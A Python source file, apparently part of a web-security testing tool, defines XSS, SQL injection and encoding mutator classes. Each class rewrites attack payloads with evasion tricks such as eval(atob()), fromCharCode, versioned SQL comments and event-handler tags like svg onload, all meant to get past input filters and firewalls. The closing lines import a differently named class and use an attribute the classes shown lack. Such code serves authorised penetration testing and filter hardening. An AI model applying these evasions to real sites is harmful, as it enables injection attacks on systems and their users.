from __future__ import annotations

import base64
import random
import re
from urllib.parse import quote

class XSSMutator:
    name = "XSS"

    def __init__(self):
        self.techniques = {
            "comment_junk": self.comment_junk,
            "slash_bypass": self.slash_bypass,
            "case_variation": self.case_variation,
            "url_encode": self.url_encode,
            "double_url_encode": self.double_url_encode,
            "html_entity": self.html_entity,
            "unicode_escape": self.unicode_escape,
            "hex_escape": self.hex_escape,
            "base64_atob": self.base64_atob,
            "string_concat": self.string_concat,
            "fromcharcode": self.fromcharcode,
            "backtick": self.backtick,
            "null_byte": self.null_byte,
            "newline_inject": self.newline_inject,
            "tab_inject": self.tab_inject,
            "whitespace_replace": self.whitespace_replace,
            "tag_alternate": self.tag_alternate,
            "attribute_overload": self.attribute_overload,
        }

    def comment_junk(self, p):
        for kw in ["script", "onerror", "onload", "alert", "svg", "img"]:
            if kw in p:
                mid = len(kw) // 2
                p = p.replace(kw, f"{kw[:mid]}/**/{kw[mid:]}")
        return p

    def slash_bypass(self, p):
        return p.replace(" ", "/")

    def case_variation(self, p):
        return "".join(
            (c.upper() if random.random() > 0.5 else c.lower()) if c.isalpha() else c
            for c in p
        )

    def url_encode(self, p):
        return quote(p, safe="")

    def double_url_encode(self, p):
        return quote(quote(p, safe=""), safe="")

    def html_entity(self, p):
        for k, v in {"<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;",
                     "(": "&#40;", ")": "&#41;"}.items():
            p = p.replace(k, v)
        return p

    def unicode_escape(self, p):
        for kw in ["alert", "onerror", "onload", "script"]:
            if kw in p:
                esc = "".join(f"\\u{ord(c):04x}" for c in kw)
                p = p.replace(kw, esc)
        return p

    def hex_escape(self, p):
        for kw in ["alert", "onerror", "onload", "script"]:
            if kw in p:
                esc = "".join(f"\\x{ord(c):02x}" for c in kw)
                p = p.replace(kw, esc)
        return p

    def base64_atob(self, p):
        if "alert(" in p:
            code = p[p.find("alert"):]
            enc = base64.b64encode(code.encode()).decode()
            p = p.replace(code, f"eval(atob('{enc}'))")
        return p

    def string_concat(self, p):
        if "alert(" in p:
            return p.replace("alert(", "window['ale'+'rt'](")
        return p

    def fromcharcode(self, p):
        if "alert(1)" in p:
            codes = ",".join(str(ord(c)) for c in "alert(1)")
            return p.replace("alert(1)", f"eval(String.fromCharCode({codes}))")
        return p

    def backtick(self, p):
        return p.replace("alert(1)", "alert`1`")

    def null_byte(self, p):
        if "script" in p:
            return p.replace("script", "scr%00ipt")
        return p

    def newline_inject(self, p):
        return p.replace("=", "=%0A")

    def tab_inject(self, p):
        return p.replace("=", "=%09")

    def whitespace_replace(self, p):
        return p.replace(" ", random.choice(["/", "\t", "\n", "/**/"]))

    def tag_alternate(self, p):
        original = p
        for k, v in {
            "<script>": "<svg/onload=alert(1)>",
            "<img": '<details open ontoggle=alert(1) x="<img',
            "<svg": '<details open ontoggle=alert(1) x="<svg',
        }.items():
            if k in original:
                p = p.replace(k, v)
        return p

    def attribute_overload(self, p):
        replacements = {
            "<img": "<Img/Src",
            "<IMG": "<Img/Src",
            "<svg": "<Svg/OnLoad",
            "<SVG": "<Svg/OnLoad",
        }
        for k, v in replacements.items():
            if k in p:
                p = p.replace(k, v)
        if "alert(1)" in p:
            p = p.replace("alert(1)", "(alert)(1)")
        return p

    def generate_all(self, payload):
        results = {}
        for name, fn in self.techniques.items():
            try:
                v = fn(payload)
                if v and v != payload:
                    results[name] = v
            except Exception:
                pass
        return results

    def generate_combinations(self, payload, depth=2):
        import itertools
        results = {}
        for combo in itertools.combinations(self.techniques.keys(), depth):
            current = payload
            try:
                for n in combo:
                    current = self.techniques[n](current)
                if current != payload:
                    results["+".join(combo)] = current
            except Exception:
                continue
        return results


class SQLMutator:
    name = "SQL"

    def __init__(self):
        self.techniques = {
            "comment_junk": self.comment_junk,
            "case_variation": self.case_variation,
            "space_to_comment": self.space_to_comment,
            "space_to_tab": self.space_to_tab,
            "space_to_newline": self.space_to_newline,
            "space_to_plus": self.space_to_plus,
            "url_encode": self.url_encode,
            "double_url_encode": self.double_url_encode,
            "hex_encode_keywords": self.hex_encode_keywords,
            "char_function": self.char_function,
            "versioned_comment": self.versioned_comment,
            "concat_string": self.concat_string,
            "null_byte": self.null_byte,
            "terminator_alt": self.terminator_alt,
            "quote_escape": self.quote_escape,
            "scientific_notation": self.scientific_notation,
            "equivalent_op": self.equivalent_op,
            "tautology_substitution": self.tautology_substitution,
            "comment_extend": self.comment_extend,
            "quote_content_hex": self.quote_content_hex,
        }

    def _replace_first_kw(self, p, kw, replacer):
        low = p.lower()
        idx = low.find(kw.lower())
        if idx == -1:
            return p
        orig = p[idx:idx + len(kw)]
        return p[:idx] + replacer(orig) + p[idx + len(kw):]

    def comment_junk(self, p):
        for kw in ["UNION", "SELECT", "WHERE", "FROM", "SLEEP", "BENCHMARK"]:
            if kw.lower() in p.lower():
                p = self._replace_first_kw(
                    p, kw,
                    lambda o: f"{o[:len(o)//2]}/**/{o[len(o)//2:]}"
                )
        return p

    def case_variation(self, p):
        return "".join(
            (c.upper() if random.random() > 0.5 else c.lower()) if c.isalpha() else c
            for c in p
        )

    def space_to_comment(self, p):
        return p.replace(" ", "/**/")

    def space_to_tab(self, p):
        return p.replace(" ", "%09")

    def space_to_newline(self, p):
        return p.replace(" ", "%0A")

    def space_to_plus(self, p):
        return p.replace(" ", "+")

    def url_encode(self, p):
        return quote(p, safe="")

    def double_url_encode(self, p):
        return quote(quote(p, safe=""), safe="")

    def hex_encode_keywords(self, p):
        for kw in ["SELECT", "UNION"]:
            if kw.lower() in p.lower():
                p = self._replace_first_kw(
                    p, kw,
                    lambda o: "0x" + o.encode().hex()
                )
        return p

    def char_function(self, p):
        for kw in ["SELECT", "UNION"]:
            if kw.lower() in p.lower():
                chars = ",".join(str(ord(c)) for c in kw)
                p = self._replace_first_kw(p, kw, lambda o, c=chars: f"CHAR({c})")
        return p

    def versioned_comment(self, p):
        for kw in ["UNION", "SELECT", "WHERE", "SLEEP"]:
            if kw.lower() in p.lower():
                p = self._replace_first_kw(p, kw, lambda o: f"/*!50000{o}*/")
        return p

    def concat_string(self, p):
        if "select" in p.lower():
            p = self._replace_first_kw(p, "SELECT", lambda o: "CONCAT('SEL','ECT')")
        return p

    def null_byte(self, p):
        for kw in ["SELECT", "UNION"]:
            if kw.lower() in p.lower():
                p = self._replace_first_kw(
                    p, kw,
                    lambda o: f"{o[:len(o)//2]}%00{o[len(o)//2:]}"
                )
        return p

    def terminator_alt(self, p):
        if "-- -" in p:
            return p.replace("-- -", "#")
        if "-- " in p:
            return p.replace("-- ", "#")
        if p.rstrip().endswith("--"):
            return p.rstrip()[:-2] + "#"
        if not any(t in p for t in ["#", "--", ";"]):
            return p + "#"
        return p

    def quote_escape(self, p):
        if "'" in p:
            return p.replace("'", "\\'")
        return p

    def scientific_notation(self, p):
        if "=1" in p:
            return p.replace("=1", "=1e0")
        return p

    def equivalent_op(self, p):
        if "=" in p and " LIKE " not in p.upper():
            return p.replace("=", " LIKE ", 1)
        return p

    def tautology_substitution(self, p):
        pairs = {
            "1=1": "'2@HI{'='2@HI{",
            "1 = 1": "'2@HI{'='2@HI{",
            "or 1=1": "or '2@HI{'='2@HI{",
            "OR 1=1": "OR '2@HI{'='2@HI{",
        }
        for k, v in pairs.items():
            if k in p:
                p = p.replace(k, v)
        return p

    def comment_extend(self, p):
        if not any(t in p for t in ["#", "--", ";"]):
            return p + " #xomlsx"
        return p

    def quote_content_hex(self, p):
        def repl(m):
            content = m.group(1)
            if not content:
                return m.group(0)
            return "0x" + content.encode().hex()
        return re.sub(r"'([^']*)'", repl, p)

    def generate_all(self, payload):
        results = {}
        for name, fn in self.techniques.items():
            try:
                v = fn(payload)
                if v and v != payload:
                    results[name] = v
            except Exception:
                pass
        return results

    def generate_combinations(self, payload, depth=2):
        import itertools
        results = {}
        for combo in itertools.combinations(self.techniques.keys(), depth):
            current = payload
            try:
                for n in combo:
                    current = self.techniques[n](current)
                if current != payload:
                    results["+".join(combo)] = current
            except Exception:
                continue
        return results


class EncodeMutator:
    name = "ENCODE"

    def __init__(self):
        self.techniques = {
            "url_encode":        self.url_encode,
            "double_url_encode": self.double_url_encode,
            "html_entity":       self.html_entity,
            "html_decimal":      self.html_decimal,
            "html_hex":          self.html_hex,
            "unicode_escape":    self.unicode_escape,
            "hex_escape":        self.hex_escape,
            "base64":            self.base64,
            "base64_urlsafe":    self.base64_urlsafe,
            "rot13":             self.rot13,
            "reverse":           self.reverse,
            "case_toggle":       self.case_toggle,
        }

    def url_encode(self, p):
        from urllib.parse import quote
        return quote(p, safe="")

    def double_url_encode(self, p):
        from urllib.parse import quote
        return quote(quote(p, safe=""), safe="")

    def html_entity(self, p):
        for k, v in {"<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;"}.items():
            p = p.replace(k, v)
        return p

    def html_decimal(self, p):
        return "".join(f"&#{ord(c)};" for c in p)

    def html_hex(self, p):
        return "".join(f"&#x{ord(c):x};" for c in p)

    def unicode_escape(self, p):
        return "".join(f"\\u{ord(c):04x}" for c in p)

    def hex_escape(self, p):
        return "".join(f"\\x{ord(c):02x}" for c in p)

    def base64(self, p):
        import base64
        return base64.b64encode(p.encode()).decode()

    def base64_urlsafe(self, p):
        import base64
        return base64.urlsafe_b64encode(p.encode()).decode()

    def rot13(self, p):
        import codecs
        return codecs.encode(p, "rot_13")

    def reverse(self, p):
        return p[::-1]

    def case_toggle(self, p):
        return p.swapcase()

    def generate_all(self, payload):
        results = {}
        for name, fn in self.techniques.items():
            try:
                v = fn(payload)
                if v and v != payload:
                    results[name] = v
            except Exception:
                pass
        return results

    def generate_combinations(self, payload, depth=2):
        import itertools
        results = {}
        for combo in itertools.combinations(self.techniques.keys(), depth):
            current = payload
            try:
                for n in combo:
                    current = self.techniques[n](current)
                if current != payload:
                    results["+".join(combo)] = current
            except Exception:
                continue
        return results
N_XSS_TECHNIQUES = len(XSSMutator().techniques)
N_SQL_TECHNIQUES = len(SQLMutator().techniques)

from .mutator import EncoderMutator  # noqa: E402

N_ENCODE_TECHNIQUES = (
    len(EncoderMutator().techniques) + len(EncoderMutator().chain_techniques)
)